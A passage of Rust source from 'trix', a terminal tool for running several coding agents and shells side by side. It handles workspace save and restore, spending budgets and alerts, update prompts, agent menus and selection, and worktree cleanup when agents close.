    /// A terminal attached: it starts from a blank screen and its own folder.
    pub fn on_attach(&mut self, cwd: PathBuf) {
        self.hits = HitMap::default();
        if matches!(self.modal, Some(Modal::New(_) | Modal::TrustSetup(_))) {
            self.dialog_hidden.set(true);
        }
        self.clock.attached(std::time::SystemTime::now());
        if cwd.is_dir() {
            self.start_dir = cwd;
        }
        // Another session may have changed them since this one started.
        let prefs = state::load_prefs();
        self.sidebar_mini = prefs.sidebar_mini;
        self.sidebar_icons = prefs.sidebar_icons;
        self.sidebar_compact = prefs.sidebar_compact;
        self.term_focused = true;
        self.mark_seen(self.focus);
        self.last_title.clear();
        self.update_title();
        if self.pending_restore.is_some() && self.modal.is_none() {
            match self.config.workspace.restore {
                crate::config::Restore::Ask => self.modal = Some(Modal::Restore(0)),
                crate::config::Restore::Always => self.restore_saved(),
                crate::config::Restore::Never => {
                    self.pending_restore = None;
                    self.unrestored.clear();
                    self.release_unheld_ports();
                    self.toast("starting fresh, as your settings say", ToastKind::Info);
                }
            }
        }
        self.dirty = true;
    }

    // ───────────────────────────── restore ─────────────────────────────

    /// Saved agents not open yet: either awaiting the restore prompt or
    /// skipped / failed during restore.
    pub fn saved_unopened(&self) -> impl Iterator<Item = &SavedAgent> {
        self.pending_restore.iter().flat_map(|p| p.agents.iter()).chain(self.unrestored.iter())
    }

    /// What a new server would need to rebuild this workspace.
    fn snapshot(&self) -> Saved {
        let mut agents = self.open_agents();
        let focus = self.agents.get(self.focus).and_then(|f| agents.iter().position(|s| s.name == f.name)).unwrap_or(0);
        // Not restored yet: what was saved still counts, the grid too.
        let mut grid = self.view == View::Grid;
        if let Some(p) = &self.pending_restore {
            agents.extend(p.agents.iter().cloned());
            grid |= p.grid;
        }
        for u in &self.unrestored {
            if !agents.iter().any(|a| a.name == u.name && a.cwd == u.cwd) {
                agents.push(u.clone());
            }
        }
        Saved { grid, ..Saved::new(focus, agents) }
    }

    /// The extra arguments this agent will be started with again (`trix
    /// args`): what the next save writes, and a restore runs.
    pub fn extra_args_mut(&mut self, id: u32) -> Option<&mut Option<String>> {
        self.specs.get_mut(&id).map(|s| &mut s.command)
    }

    /// The agents open now, as they'd be started again (saved workspace,
    /// `trix layout save`).
    pub fn open_agents(&self) -> Vec<SavedAgent> {
        self
            .agents
            .iter()
            .filter(|a| a.state != State::Exited || self.parked.contains(&a.id))
            .filter_map(|a| {
                let spec = self.specs.get(&a.id)?;
                // Claude names its conversation at start, but writes it only
                // with the first message: until then `--resume` finds nothing.
                let written = a.transcript.as_ref().is_none_or(|p| p.exists());
                // A clone's conversation is its own once the agent says so.
                let own = a.forked_from.is_none() || a.session != a.forked_from;
                let session = if a.kind.resumes() && (!a.session_named_by_trix || a.turn_seen) && written && own { a.session.clone() } else { None };
                Some(SavedAgent {
                    kind: a.kind.label().into(),
                    name: a.name.clone(),
                    // A shell may have cd'd since; agents stay where they started.
                    cwd: if a.kind == Kind::Shell { a.live_cwd() } else { spec.cwd.clone() },
                    command: spec.command.clone(),
                    // An id trix made up for Grok names no conversation until
                    // a turn; one it resumed does from the start.
                    // Back in its own conversation, it still started with the original's.
                    inherited: if session.is_some() { crate::usage::to_list(&a.inherited) } else { Vec::new() },
                    session,
                    pinned: a.pinned,
                    family: a.family.clone(),
                })
            })
            .collect()
    }

    /// Save the workspace if it changed since last time. A save that fails
    /// (disk full, read-only folder) is retried when the workspace changes or
    /// a minute later, and logged once, not every second.
    pub fn persist(&mut self) {
        let snap = self.snapshot();
        if self.last_saved.as_ref() == Some(&snap) {
            return;
        }
        if self.save_failed.as_ref().is_some_and(|(s, at)| *s == snap && at.elapsed() < Duration::from_secs(60)) {
            return;
        }
        match state::store(&snap) {
            Ok(()) => {
                if self.save_failed.take().is_some() {
                    eprintln!("trix: saving the workspace works again");
                }
                self.last_saved = Some(snap);
            }
            Err(e) => {
                if self.save_failed.is_none() {
                    eprintln!("trix: could not save workspace to {}: {e} (retrying quietly)", state::path().display());
                }
                self.save_failed = Some((snap, Instant::now()));
            }
        }
    }

    /// Relaunch the saved agents: Claude and Codex back in their conversation,
    /// shells in their folder. Custom commands could do anything when re-run,
    /// so they come back stopped and wait for an Enter.
    fn restore_saved(&mut self) {
        let Some(saved) = self.pending_restore.take() else { return };
        let (mut restored, mut resumed, mut skipped) = (0, 0, Vec::new());
        let mut focus = None;
        // Every agent is started at once (`start_all`): (run, keep) for each,
        // and what to do with it once it's up.
        let (mut jobs, mut notes) = (Vec::new(), Vec::new());
        // Names given out so far: the agents before it aren't open yet.
        let mut names = self.pending_names();
        for (i, s) in saved.agents.into_iter().enumerate() {
            let Some(kind) = Kind::from_label(&s.kind) else { continue };
            if !s.cwd.is_dir() {
                skipped.push(s.name.clone());
                self.unrestored.push(s);
                continue;
            }
            let orig = s.clone();
            let pinned = s.pinned;
            let family = s.family.clone();
            let inherited: crate::usage::Spend = s.inherited.into_iter().collect();
            let resume = s.session.clone().filter(|_| kind.resumes());
            let name = unique_with(&self.agents, &names, &s.name);
            names.push(name.clone());
            let spec = Spawn {
                kind,
                name,
                cwd: s.cwd,
                command: s.command,
                prompt: None,
                branch_note: Some(if resume.is_some() { "resuming conversation" } else { "restored" }.into()),
                resume,
                fork: false,
                runtime: Default::default(),
            };
            let parked = kind == Kind::Custom;
            let resumes = spec.resume.is_some();
            if parked {
                let cmd = spec.command.clone().unwrap_or_default();
                let note = shell_words::quote(&format!("  was running: {cmd}")).into_owned();
                let shown = Spawn {
                    command: Some(format!("printf '%s\\n' '' '  restored from your last session' {note} '  press enter to start it again'")),
                    ..clone_spec(&spec)
                };
                jobs.push((shown, spec));
            } else {
                jobs.push((clone_spec(&spec), spec));
            }
            notes.push((i, pinned, parked, resumes, inherited, family, orig));
        }
        let started = self.start_all(jobs);
        for ((i, pinned, parked, resumes, inherited, family, orig), res) in notes.into_iter().zip(started) {
            match res {
                Ok(id) => {
                    restored += 1;
                    if resumes {
                        resumed += 1;
                    }
                    if parked {
                        self.parked.insert(id);
                    }
                    let Some(at) = self.agents.iter().position(|a| a.id == id) else { continue };
                    self.agents[at].family = family;
                    if resumes {
                        self.agents[at].inherited = inherited;
                    }
                    // Saved in list order, so the pinned ones come back on top.
                    if pinned && self.agents.iter().filter(|a| a.pinned).count() < PIN_LIMIT {
                        self.agents[at].pinned = true;
                    }
                    if i == saved.focus || focus.is_none() {
                        focus = Some(at);
                    }
                }
                Err(e) => {
                    self.unrestored.push(orig);
                    self.toast(format!("could not restore: {e}"), ToastKind::Bad);
                }
            }
        }
        if let Some(f) = focus {
            self.set_focus(f);
        }
        if saved.grid && restored > 0 {
            self.view = View::Grid;
        }
        let mut msg = format!("restored {restored} agent{}", if restored == 1 { "" } else { "s" });
        if resumed > 0 {
            msg.push_str(&format!(" · {resumed} conversation{} resumed", if resumed == 1 { "" } else { "s" }));
        }
        if !skipped.is_empty() {
            msg.push_str(&format!(" · skipped {} (folder gone)", skipped.join(", ")));
        }
        // One toast at a time: `start_all`'s word on your instructions goes here.
        let unused = if restored > 0 { crate::instructions::user().err() } else { None };
        let kind = if unused.is_some() { ToastKind::Bad } else if skipped.is_empty() { ToastKind::Good } else { ToastKind::Info };
        if let Some(e) = unused {
            msg.push_str(&format!(" · {e}"));
        }
        self.toast(msg, kind);
        self.release_unheld_ports();
        // Reconnect assignments before a restored worker can report.
        self.drive_missions();
    }

    /// A holder this server didn't take on (from a newer trix) is an agent
    /// it can't see the folder of: its worktree may be one of these.
    fn holders_unseen(&self) -> bool {
        !cfg!(test) && crate::holder::discover(crate::session::name()).len() > self.agents.iter().filter(|a| a.holder.is_some()).count()
    }

    /// The saved workspace is settled: only worktrees with an agent open now
    /// keep their ports.
    fn release_unheld_ports(&self) {
        if self.holders_unseen() {
            return;
        }
        let open = self
            .agents
            .iter()
            .map(|a| self.specs.get(&a.id).map_or(a.cwd.clone(), |s| s.cwd.clone()))
            .chain(self.pending_dirs().cloned())
            .chain(self.saved_unopened().map(|s| s.cwd.clone()));
        crate::worktree::keep_only(open.collect::<Vec<_>>());
    }

    /// The server is stopping: only worktrees a restore can come back to
    /// keep their ports. A pane left exited isn't one of them.
    pub fn release_unsaved_ports(&self) {
        if self.holders_unseen() {
            return;
        }
        crate::worktree::keep_only(self.snapshot().agents.into_iter().map(|a| a.cwd).collect::<Vec<_>>());
    }

    /// Nobody is looking any more: every state change becomes a notification.
    pub fn on_detach(&mut self) {
        self.clock.detached(std::time::SystemTime::now());
        // Gone (alt+d, or the terminal closed): a click must not raise a
        // window by a pid that may be someone else's by now.
        self.client_pid = None;
        self.term_focused = false;
        self.drag = None;
        self.modal = None;
    }

    /// Plain-text status for `trix ls`.
    pub fn listing(&self) -> String {
        self.listing_at(std::time::SystemTime::now())
    }

    /// How long nobody (no controller attached) and nothing has used this
    /// session, and how long since the controller left: `None` for either
    /// while someone is attached.
    /// A terminal is in control of this session.
    pub fn controlled(&self) -> bool {
        self.out.controlled()
    }

    pub fn left_alone(&self, now: std::time::SystemTime) -> (Option<Duration>, Option<Duration>) {
        let attached = self.controlled();
        (self.clock.idle(now, attached), self.clock.detached_for(now, attached))
    }

    /// The hint lines for a session left alone past `[session] idle_after`.
    fn idle_hints(&self, now: std::time::SystemTime) -> Vec<String> {
        let blocked: Vec<(String, Duration)> = self.agents.iter().filter(|a| a.state == State::Blocked).map(|a| (a.name.clone(), now.duration_since(a.state_at).unwrap_or_default())).collect();
        crate::idle::hint(crate::session::name(), self.left_alone(now).0, &blocked, self.config.session.idle_after)
    }

    fn listing_at(&self, now: std::time::SystemTime) -> String {
        let count = |s: State| self.agents.iter().filter(|a| a.state == s).count();
        let session = if crate::session::is_default() { String::new() } else { format!("{} · ", crate::session::name()) };
        let mut out = format!(
            "trix · {session}{} agent{} · {} need{} you · {} working · {} done\n",
            self.agents.len(),
            if self.agents.len() == 1 { "" } else { "s" },
            count(State::Blocked),
            if count(State::Blocked) == 1 { "s" } else { "" },
            count(State::Working),
            count(State::Done),
        );
        if self.viewers > 0 {
            out.insert_str(out.len() - 1, &format!(" · {} watching", self.viewers));
        }
        let (idle, detached) = self.left_alone(now);
        if let Some(d) = detached {
            out.insert_str(out.len() - 1, &format!(" · detached {}", crate::idle::coarse(d)));
        }
        // Said once it's worth saying: a minute, not every pause.
        if let Some(i) = idle.filter(|i| i.as_secs() >= 60) {
            out.insert_str(out.len() - 1, &format!(" · idle {}", crate::idle::coarse(i)));
        }
        let spent = self.totals();
        if crate::usage::total(&spent).total() > 0 {
            let c = self.cost_of(&spent);
            let budget = self.config.cost.budget.map(|b| format!(" of {}", crate::cost::usd(b))).unwrap_or_default();
            out.insert_str(out.len() - 1, &format!(" · {}{budget} · {} tokens", crate::cost::label(&c), crate::usage::tokens(crate::usage::total(&spent).total())));
        }
        let w = self.agents.iter().map(|a| a.name.chars().count()).max().unwrap_or(0);
        for (i, a) in self.agents.iter().enumerate() {
            let since = crate::ui::fmt_dur(a.state_since.elapsed());
            let mark = if a.unseen { "•" } else { " " };
            let name = format!("{:<w$}", crate::hooks::printable(&a.name));
            out.push_str(&format!(
                "{:>2} {mark} {name}  {:<8}  {:<9} {:>6}  {}  {}\n",
                self.agent_number(i),
                a.kind.label(),
                a.state.label(),
                since,
                crate::hooks::one_line(&a.activity, 50),
                crate::hooks::printable(&tilde(&a.cwd)),
            ));
        }
        for h in self.idle_hints(now) {
            out.push_str(&h);
            out.push('\n');
        }
        out
    }

    /// Every agent's spend added up, those closed since the server started too.
    pub fn totals(&self) -> crate::usage::Spend {
        let mut s = self.closed_spend.clone();
        for a in &self.agents {
            crate::usage::merge(&mut s, &a.spend);
        }
        s
    }

    pub fn cost_of(&self, spend: &crate::usage::Spend) -> crate::cost::Cost {
        crate::cost::cost(spend, &self.config.cost.prices, self.live_prices())
    }

    /// The live price list, unless the config turned it off.
    pub fn live_prices(&self) -> Option<&crate::prices::Live> {
        self.price_feed.live.as_deref().filter(|_| self.config.cost.live_prices)
    }

    /// A newer trix release to alert the user about, unless checks are off,
    /// the user skipped this version, or the binary on disk was already replaced.
    pub fn available_update(&self) -> Option<&str> {
        if !self.config.workspace.check_updates || self.binary().1 {
            return None;
        }
        let latest = self.update_feed.latest.as_deref()?;
        if !crate::update::is_newer(latest, env!("CARGO_PKG_VERSION")) {
            return None;
        }
        if self.skipped_update.as_deref() == Some(latest) {
            return None;
        }
        Some(latest)
    }

    /// The binary on disk has been replaced after an update became available:
    /// offer a top-bar pill to restart onto the new version.
    pub fn restart_for_update(&self) -> Option<&str> {
        if !self.binary().1 {
            return None;
        }
        self.update_launched
            .as_deref()
            .or_else(|| self.update_feed.latest.as_deref().filter(|v| crate::update::is_newer(v, env!("CARGO_PKG_VERSION"))))
    }

    /// Open the confirmation modal for the available update.
    pub fn open_update(&mut self) {
        let Some(latest) = self.available_update().map(str::to_string) else { return };
        let plan = self
            .update_feed
            .plan
            .clone()
            .filter(|p| p.version == latest)
            .unwrap_or_else(|| crate::update::detect(&self.exe, &latest));
        self.modal = Some(Modal::Update(Box::new(UpdateAsk {
            current: env!("CARGO_PKG_VERSION").into(),
            latest,
            plan,
            sel: 0,
        })));
        self.dirty = true;
    }

    fn launch_update(&mut self, plan: crate::update::Plan) {
        if cfg!(test) {
            self.update_launched = Some(plan.version.clone());
            self.toast(format!("opened terminal to update trix to v{}", plan.version), ToastKind::Good);
            return;
        }
        match crate::update::launch_in_terminal(&plan) {
            Ok(term) => {
                self.update_launched = Some(plan.version.clone());
                self.toast(format!("opened {term} to update trix to v{}", plan.version), ToastKind::Good);
            }
            Err(e) => self.toast(format!("couldn't open terminal: {e}"), ToastKind::Bad),
        }
    }

    /// This month's spend and what it cost, every session's.
    pub fn month_cost(&self) -> (crate::usage::Spend, crate::cost::Cost) {
        let spend = self.month.1.total();
        let c = self.cost_of(&spend);
        (spend, c)
    }

    /// This month's level (`cost::level`) against the monthly budget.
    pub fn month_level(&self) -> u8 {
        crate::cost::level(self.month_cost().1.usd, self.config.cost.monthly_budget, self.config.cost.warn_at)
    }

    /// The workspace's level (`cost::level`) against its budget, and one agent's against its.
    pub fn budget_levels(&self) -> (u8, Vec<u8>) {
        let c = &self.config.cost;
        let total = crate::cost::level(self.cost_of(&self.totals()).usd, c.budget, c.warn_at);
        (total, self.agents.iter().map(|a| crate::cost::level(self.cost_of(&a.spend).usd, c.agent_budget, c.warn_at)).collect())
    }

    /// Say so once when the workspace, or an agent, gets near its budget
    /// and again when it goes over. Falling back below (a budget raised)
    /// makes it say so again next time. Returns the last thing said, which
    /// is the toast on screen.
    fn check_budgets(&mut self) -> Option<String> {
        let (total, each) = self.budget_levels();
        let c = self.config.cost.clone();
        // What to say, whether it's over, and what it's about.
        let mut alerts: Vec<(String, bool, About)> = Vec::new();
        if total > self.budget_level
            && let Some(b) = c.budget
        {
            let spent = crate::cost::usd(self.cost_of(&self.totals()).usd);
            alerts.push(match total {
                2 => (format!("over budget: {spent} spent, the budget is {}", crate::cost::usd(b)), true, About::Budget),
                _ => (format!("{spent} spent, {}% of the {} budget", c.warn_at, crate::cost::usd(b)), false, About::Budget),
            });
        }
        self.budget_level = total;
        let month = self.month_level();
        if month > self.month_level
            && let Some(b) = c.monthly_budget
        {
            let spent = crate::cost::usd(self.month_cost().1.usd);
            alerts.push(match month {
                2 => (format!("over the monthly budget: {spent} spent this month, the budget is {}", crate::cost::usd(b)), true, About::MonthlyBudget),
                _ => (format!("{spent} spent this month, {}% of the {} monthly budget", c.warn_at, crate::cost::usd(b)), false, About::MonthlyBudget),
            });
        }
        self.month_level = month;
        for (i, level) in each.into_iter().enumerate() {
            let a = &self.agents[i];
            if level > a.budget_level
                && let Some(b) = c.agent_budget
            {
                let spent = crate::cost::usd(self.cost_of(&a.spend).usd);
                alerts.push(match level {
                    2 => (format!("{} is over its budget: {spent} of {}", a.name, crate::cost::usd(b)), true, About::Agent(a.id)),
                    _ => (format!("{} has spent {spent}, {}% of its {} budget", a.name, c.warn_at, crate::cost::usd(b)), false, About::Agent(a.id)),
                });
            }
            self.agents[i].budget_level = level;
        }
        // The one that matters most goes last, so it's the toast that stays.
        alerts.sort_by_key(|(_, over, _)| *over);
        let mut said = None;
        for (text, over, about) in alerts {
            self.toast(text.clone(), if over { ToastKind::Bad } else { ToastKind::Info });
            if over {
                self.budget_alert(&text, about);
            }
            said = Some(text);
        }
        said
    }

    /// Over a budget: a desktop notification and the bell, as the
    /// notification settings have them.
    /// `about`: whose budget. An agent's own is the pane a click opens.
    fn budget_alert(&mut self, body: &str, about: About) {
        let title = if crate::session::is_default() { "trix: over budget".to_string() } else { format!("trix: over budget · {}", crate::session::name()) };
        let (desktop, bell) = (self.config.notify.desktop, self.config.notify.bell);
        if desktop && !cfg!(test) {
            let notice = desktop_notify(&title, body, true, self.on_click(about.agent()));
            self.keep_notice(about, notice);
        }
        if bell && !self.term_focused {
            self.out.send_all(b"\x07");
        }
    }

    pub fn focused(&self) -> Option<&Agent> {
        self.agents.get(self.focus)
    }

    fn index_of(&self, id: u32) -> Option<usize> {
        self.agents.iter().position(|a| a.id == id)
    }

    /// The number bound to `self.agents[i]` (`alt+1..9` and `trix ls`), kept
    /// across reorders. Falls back to `i + 1` when unset (e.g. in unit tests
    /// that push an agent directly).
    pub fn agent_number(&self, i: usize) -> usize {
        let n = self.agents[i].number;
        if n > 0 { n } else { i + 1 }
    }

    /// Lowest positive number not currently bound to any open agent.
    fn next_number(&self) -> usize {
        (1..).find(|&n| !(0..self.agents.len()).any(|i| self.agent_number(i) == n)).unwrap()
    }

    /// Focus the agent bound to `number` (`alt+1..9`), wherever it is in the list.
    pub fn focus_number(&mut self, number: usize) {
        if let Some(i) = (0..self.agents.len()).find(|&i| self.agent_number(i) == number) {
            self.set_focus(i);
        }
    }

    /// What an agent's menu offers, in order. Nothing once it's gone. The
    /// menu of a selected agent is the selection's: what it offers is for
    /// all of them, and a name is one agent's, so there's no rename.
    pub fn menu_items(&self, id: u32) -> Vec<MenuItem> {
        let Some(a) = self.agents.iter().find(|a| a.id == id) else { return Vec::new() };
        if self.menu_is_bulk(id) {
            let mut items = Vec::new();
            if self.selected_agents().any(|a| a.state == State::Exited) {
                items.push(MenuItem::Restart);
            }
            items.extend([MenuItem::CopyPath, MenuItem::Select, MenuItem::Close]);
            return items;
        }
        let mut items = vec![MenuItem::Rename, MenuItem::Review, MenuItem::Clone];
        if a.state == State::Exited {
            items.push(MenuItem::Restart);
        }
        items.extend([MenuItem::CopyPath, MenuItem::Select, MenuItem::Close]);
        items
    }

    /// Is this agent's menu the selection's?
    pub fn menu_is_bulk(&self, id: u32) -> bool {
        self.selected.contains(&id)
    }

    /// What a menu item says: in the selection's menu, how many it's for.
    pub fn menu_label(&self, id: u32, item: MenuItem) -> String {
        if !self.menu_is_bulk(id) {
            return item.label().into();
        }
        let n = self.selected.len();
        let agents = |n: usize| format!("{n} agent{}", if n == 1 { "" } else { "s" });
        match item {
            MenuItem::Restart => format!("Restart {} exited", self.selected_agents().filter(|a| a.state == State::Exited).count()),
            MenuItem::CopyPath => format!("Copy {} folder path{}", n, if n == 1 { "" } else { "s" }),
            MenuItem::Close => format!("Close {}", agents(n)),
            MenuItem::Select => "Unselect all".into(),
            MenuItem::Rename | MenuItem::Review | MenuItem::Clone => item.label().into(),
        }
    }

    pub fn open_menu(&mut self, id: u32, at: Option<(u16, u16)>) {
        let Some(i) = self.index_of(id) else { return };
        // On an exited agent, restarting it is what you most likely came for.
        let sel = if self.menu_is_bulk(id) {
            if self.selected_agents().any(|a| a.state == State::Exited) { MenuItem::Restart } else { MenuItem::CopyPath }
        } else if self.agents[i].state == State::Exited {
            MenuItem::Restart
        } else {
            MenuItem::Rename
        };
        self.modal = Some(Modal::Menu(Menu { agent: id, at, sel }));
        self.dirty = true;
    }

    /// The menu key: the focused agent's menu, by its name on screen. With a
    /// selection, the selection's, by the focused agent if it's selected.
    fn open_focused_menu(&mut self) {
        let focused = self.focused().map(|a| a.id);
        let Some(id) = focused.filter(|id| self.selected.is_empty() || self.selected.contains(id)).or_else(|| self.selected_agents().next().map(|a| a.id))
        else {
            return;
        };
        let on = |hits: &[(Rect, u32)]| hits.iter().find(|(_, i)| *i == id).map(|(r, _)| (r.x + 2, r.y + 1));
        let at = on(&self.hits.titles).or_else(|| on(&self.hits.cards));
        self.open_menu(id, at);
    }

    fn run_menu(&mut self, id: u32, item: MenuItem) {
        self.modal = None;
        self.dirty = true;
        let Some(i) = self.index_of(id) else { return };
        if self.menu_is_bulk(id) {
            match item {
                MenuItem::Rename | MenuItem::Review | MenuItem::Clone => {}
                MenuItem::Restart => self.restart_selected(),
                MenuItem::CopyPath => {
                    let paths: Vec<String> = self.selected_agents().map(|a| a.live_cwd().display().to_string()).collect();
                    copy_to_clipboard(&self.out, &paths.join("\n"));
                    self.toast(format!("copied {} folder path{}", paths.len(), if paths.len() == 1 { "" } else { "s" }), ToastKind::Good);
                }
                MenuItem::Close => self.ask_close_selected(),
                MenuItem::Select => self.clear_selection(),
            }
            return;
        }
        match item {
            MenuItem::Rename => self.start_rename(id),
            MenuItem::Review => self.open_review(id),
            MenuItem::Clone => self.clone_agent(id),
            MenuItem::Restart => self.restart(i),
            MenuItem::CopyPath => {
                // Where it is now: a shell may have moved since it started.
                let cwd = self.agents[i].live_cwd();
                copy_to_clipboard(&self.out, &cwd.display().to_string());
                self.toast(format!("copied {}", tilde(&cwd)), ToastKind::Good);
            }
            MenuItem::Close => self.ask_close(id),
            MenuItem::Select => self.toggle_selected(id),
        }
    }

    // ─────────────────────────── selection ───────────────────────────

    /// The selected agents, in the list's order.
    pub fn selected_agents(&self) -> impl Iterator<Item = &Agent> {
        self.agents.iter().filter(|a| self.selected.contains(&a.id))
    }

    /// alt+click on a card, or alt+x: in the selection, or out of it.
    pub fn toggle_selected(&mut self, id: u32) {
        let Some(i) = self.index_of(id) else { return };
        let name = self.agents[i].name.clone();
        let picked = match self.selected.iter().position(|&s| s == id) {
            Some(p) => {
                self.selected.remove(p);
                false
            }
            None => {
                self.selected.push(id);
                true
            }
        };
        let n = self.selected.len();
        let msg = match (picked, n) {
            (false, 0) => format!("unselected {name} · nothing selected"),
            (true, _) => format!("selected {name} · {n} selected"),
            (false, _) => format!("unselected {name} · {n} selected"),
        };
        self.toast(msg, ToastKind::Info);
        self.keep_grid_focus();
        self.dirty = true;
    }

    pub fn clear_selection(&mut self) {
        if self.selected.is_empty() {
            return;
        }
        self.selected.clear();
        self.toast("nothing selected", ToastKind::Info);
        self.dirty = true;
    }

    /// Agent `i`'s place among the agents the grid shows: the selected ones,
    /// or with none selected, all. `None`: the grid leaves it out.
    pub fn grid_slot(&self, i: usize) -> Option<usize> {
        let a = self.agents.get(i)?;
        if self.selected.is_empty() {
            return Some(i);
        }
        if !self.selected.contains(&a.id) {
            return None;
        }
        Some(self.agents[..i].iter().filter(|a| self.selected.contains(&a.id)).count())
    }

    /// The agents the grid shows, by index, in order.
    pub fn grid_shown(&self) -> Vec<usize> {
        (0..self.agents.len()).filter(|&i| self.grid_slot(i).is_some()).collect()
    }

    /// The grid shows the selection: keep the focus on an agent in it, the
    /// next one after where it was if it just left.
    fn keep_grid_focus(&mut self) {
        if self.view != View::Grid || self.grid_slot(self.focus).is_some() {
            return;
        }
        let shown = self.grid_shown();
        if let Some(&i) = shown.iter().find(|&&i| i > self.focus).or(shown.first()) {
            self.set_focus(i);
        }
    }

    /// alt+w with a selection: close them all, asking first if any still runs.
    fn ask_close_selected(&mut self) {
        let ids: Vec<u32> = self.selected_agents().map(|a| a.id).collect();
        if ids.is_empty() {
            return;
        }
        if self.selected_agents().all(|a| a.state == State::Exited) {
            let left = self.left_by(&ids);
            self.close_many(&ids);
            self.check_kept(left);
        } else {
            self.modal = Some(Modal::ConfirmCloseMany(ids.clone(), 0));
            self.check_close(ids);
        }
    }

    fn close_many(&mut self, ids: &[u32]) {
        let mut n = 0;
        for &id in ids {
            if self.index_of(id).is_some() {
                self.close(id);
                n += 1;
            }
        }
        if n > 1 {
            self.toast(format!("closed {n} agents"), ToastKind::Info);
        }
    }

    /// The selection's menu: restart every exited agent in it.
    fn restart_selected(&mut self) {
        let exited: Vec<u32> = self.selected_agents().filter(|a| a.state == State::Exited).map(|a| a.id).collect();
        for id in &exited {
            if let Some(i) = self.index_of(*id) {
                self.restart(i);
            }
        }
        if exited.len() > 1 {
            self.toast(format!("restarted {} agents", exited.len()), ToastKind::Good);
        }
    }

    /// Would a broadcast to `target` reach this agent?
    pub fn reaches(&self, a: &Agent, target: BroadcastTarget) -> bool {
        (target != BroadcastTarget::Selected || self.selected.contains(&a.id)) && broadcast_reaches(a, target)
    }

    fn start_rename(&mut self, id: u32) {
        if let Some(i) = self.index_of(id) {
            self.modal = Some(Modal::Rename(id, TextInput::new(&self.agents[i].name)));
            self.dirty = true;
        }
    }

    /// Close an exited agent; ask first about one that still runs.
    fn ask_close(&mut self, id: u32) {
        match self.index_of(id).map(|i| self.agents[i].state) {
            Some(State::Exited) => {
                let left = self.left_by(&[id]);
                self.close(id);
                self.check_kept(left);
            }
            Some(_) => {
                self.modal = Some(Modal::ConfirmClose(id, 0));
                self.check_close(vec![id]);
            }
            None => {}
        }
    }

    // ───────────────────────────── a worktree left behind ─────────────────────────────

    /// The worktrees of trix's that `ids` are in and that no other agent of
    /// this session is in, by where it started or where it is now. Who'd
    /// come back to each (the restore offer) goes along.
    fn left_by(&self, ids: &[u32]) -> Vec<Left> {
        let inside = |p: &Path, tree: &Path| p.starts_with(tree) || p.canonicalize().is_ok_and(|c| c.starts_with(tree));
        let mut out: Vec<Left> = Vec::new();
        for a in self.agents.iter().filter(|a| ids.contains(&a.id)) {
            let start = self.specs.get(&a.id).map_or(a.cwd.clone(), |s| s.cwd.clone());
            let Some(tree) = crate::worktree::managed_root(&start).or_else(|| crate::worktree::managed_root(&a.live_cwd())) else { continue };
            let tree = tree.canonicalize().unwrap_or(tree);
            if out.iter().any(|l| l.tree == tree) || self.pending_dirs().any(|p| inside(p, &tree)) {
                continue;
            }
            let here = self.agents.iter().filter(|o| !ids.contains(&o.id)).filter(|o| self.specs.get(&o.id).is_some_and(|s| inside(&s.cwd, &tree)) || inside(&o.live_cwd(), &tree)).map(|o| o.name.clone()).collect();
            let offered = self.saved_unopened().filter(|s| inside(&s.cwd, &tree)).map(|s| s.name.clone()).collect();
            out.push(Left { tree, here, offered });
        }
        out
    }

    /// Close `id` (`trix close`), and say which worktrees of trix's it
    /// leaves that no other agent here is in: each with who else uses it,
    /// to be asked on another thread.
    pub fn close_leaving(&mut self, id: u32) -> Vec<(PathBuf, Users)> {
        let left = self.left_by(&[id]);
        self.close(id);
        left.into_iter().map(|l| (l.tree.clone(), Box::new(crate::worktree::users_later(l.tree, l.here, l.offered)) as Users)).collect()
    }

    /// Look at `left` on another thread, then send `done` what was found.
    fn look_later(&self, left: Vec<Left>, done: impl FnOnce(Vec<crate::offer::Found>) -> AppEvent + Send + 'static) {
        let tx = self.tx.clone();
        let jobs: Vec<_> = left.into_iter().map(|l| (l.tree.clone(), crate::worktree::users_later(l.tree, l.here, l.offered))).collect();
        let _ = std::thread::Builder::new().name("trix-offer".into()).spawn(move || {
            let found = jobs.into_iter().filter_map(|(tree, users)| crate::offer::look(&tree, users)).collect();
            let _ = tx.send(done(found));
        });
    }

    /// A close dialog opened for `ids`: look at the worktrees they'd leave,
    /// off this thread. Until it answers, the dialog says it's checking and
    /// has no `r`.
    fn check_close(&mut self, ids: Vec<u32>) {
        self.close_check = None;
        if self.config.worktree.on_close == crate::config::OnClose::Keep {
            return;
        }
        let left = self.left_by(&ids);
        if left.is_empty() {
            return;
        }
        self.next_check += 1;
        let token = self.next_check;
        self.close_check = Some(CloseCheck { token, found: None });
        self.look_later(left, move |found| AppEvent::Offer(token, found));
    }

    /// An exited agent closed: say so if it left a worktree that could go.
    fn check_kept(&mut self, left: Vec<Left>) {
        if left.is_empty() || self.config.worktree.on_close == crate::config::OnClose::Keep {
            return;
        }
        self.look_later(left, AppEvent::Kept);
    }

    fn on_offer(&mut self, token: u64, found: Vec<crate::offer::Found>) {
        let Some(c) = self.close_check.as_mut().filter(|c| c.token == token) else { return };
        c.found = Some(found);
        // A button more: the one you'd moved to ("keep") stays where it was,
        // and the old 2-button hit rects are stale until the next draw.
        if c.removable() {
            self.hits.dialog.clear();
            if let Some(Modal::ConfirmClose(_, sel) | Modal::ConfirmCloseMany(_, sel)) = &mut self.modal
                && *sel == CONFIRM_BUTTONS.len() - 1
            {
                *sel = CLOSE_REMOVE_BUTTONS.len() - 1;
            }
        }
        self.dirty = true;
    }

    /// The close dialog's buttons as they are now.
    pub fn close_buttons(&self) -> &'static [(&'static str, &'static str)] {
        if self.close_check.as_ref().is_some_and(CloseCheck::removable) { &CLOSE_REMOVE_BUTTONS } else { &CONFIRM_BUTTONS }
    }

    /// The close dialog's `r`: close `ids`, then remove the worktrees found
    /// safe, looking again first, off this thread.
    fn close_and_clean(&mut self, ids: &[u32]) {
        let found: Vec<crate::offer::Found> = self.close_check.take().and_then(|c| c.found).unwrap_or_default().into_iter().filter(crate::offer::Found::removable).collect();
        let left = self.left_by(ids);
        if ids.len() == 1 {
            self.close(ids[0]);
        } else {
            self.close_many(ids);
        }
        let jobs: Vec<_> = found
            .into_iter()
            .filter_map(|f| {
                let l = left.iter().find(|l| l.tree == f.tree)?;
                Some((f, crate::worktree::users_later(l.tree.clone(), l.here.clone(), l.offered.clone())))
            })
            .collect();
        if jobs.is_empty() {
            return;
        }
        let tx = self.tx.clone();
        let _ = std::thread::Builder::new().name("trix-clean".into()).spawn(move || {
            let done = jobs.into_iter().map(|(f, users)| crate::offer::remove(&f, users)).collect();
            let _ = tx.send(AppEvent::Cleaned(done));
        });
    }

